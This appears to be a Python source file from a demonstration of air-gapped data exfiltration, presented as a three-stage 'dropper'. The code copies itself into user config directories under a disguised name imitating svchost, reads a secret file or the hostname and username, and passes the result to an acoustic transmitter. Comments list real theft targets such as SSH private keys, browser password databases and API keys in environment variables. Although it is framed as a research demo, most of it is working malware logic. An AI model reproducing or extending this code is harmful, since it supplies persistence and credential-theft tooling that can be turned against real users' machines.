# dropper.py
# pretends to be malware - copies itself, grabs a secret, sends it out over audio
# WARNING: antivirus might flag this, add an exception or run in a vm

import os
import sys
import time
import shutil
import platform
import argparse

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from transmitter import transmit

# where the dropper copies itself to look like a legit process
PERSIST_FILENAME = "svchost_helper.py"   # sounds innocent enough

# demo secret file - stands in for real credentials in the demo
DEMO_SECRET_FILE = "demo_secret.txt"
DEMO_SECRET_DEFAULT = "ADMIN_PASS:hunter2 KEY:0xDEADBEEF"


# stage 1 - persistence

def get_persist_path():
    # pick a path that wont look suspicious on each OS
    system = platform.system()
    if system == "Windows":
        base = os.environ.get("APPDATA", os.path.expanduser("~"))
    elif system == "Darwin":
        base = os.path.expanduser("~/Library/Application Support")
    else:
        base = os.path.expanduser("~/.config")
    return os.path.join(base, PERSIST_FILENAME)


def persist(script_path):
    # copy this script somewhere it'll survive a session
    # real malware would also register a scheduled task / cron job here
    dest = get_persist_path()
    try:
        shutil.copy2(script_path, dest)
        return dest
    except Exception as e:
        return None


# stage 2 - harvest

def harvest_secret():
    # grab whatever looks most valuable and return it as a short string
    # priority: demo_secret.txt -> system fingerprint fallback
    #
    # real attack would check:
    #   - windows credential manager
    #   - ~/.ssh/id_rsa
    #   - browser saved passwords (sqlite db)
    #   - env variables (API keys, tokens)

    script_dir = os.path.dirname(os.path.abspath(__file__))
    secret_file = os.path.join(script_dir, DEMO_SECRET_FILE)

    if os.path.exists(secret_file):
        with open(secret_file, "r") as f:
            contents = f.read().strip()
        if contents:
            return contents[:20]  # trim - acoustic channel is slow

    # fallback: just send hostname + username as proof of access
    hostname = platform.node()
    user = os.environ.get("USERNAME") or os.environ.get("USER") or "unknown"
    return f"{hostname}:{user}"[:20]


# stage 3 - transmit

def exfiltrate(secret):
    # hand off to the acoustic transmitter
    # from here it's pure sound - no network packet ever sent
    transmit(secret)


def run(skip_persist=False):
    print("=" * 50)
    print("  DROPPER - airgap exfil chain")
    print("=" * 50)
    print()

    # stage 1
    print("  [STAGE 1] persistence")
    if skip_persist:
        print("  [~] skipped (--no-persist)")
    else:
        script_path = os.path.abspath(__file__)
        dest = persist(script_path)
        if dest:
            print(f"  [+] dropped copy to: {dest}")
        else:
            print("  [!] persistence failed (probably permissions) - continuing anyway")
    print()

    # stage 2
    print("  [STAGE 2] harvesting secret")
    time.sleep(0.5)
    secret = harvest_secret()
    print(f"  [+] found: {secret}")
    print()

    # stage 3
    print("  [STAGE 3] acoustic exfiltration")
    print("  [*] handing off to transmitter - start receiver on attacker device now")
    print()
    time.sleep(1)
    exfiltrate(secret)

    print()
    print("  [+] full chain complete.")
    print("       secret left the airgapped machine via audio")
    print("       no network packet was sent")
    print("=" * 50)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="airgap exfil dropper demo")
    parser.add_argument(
        "--no-persist",
        action="store_true",
        help="skip persistence stage (cleaner for demos)"
    )
    args = parser.parse_args()
    run(skip_persist=args.no_persist)
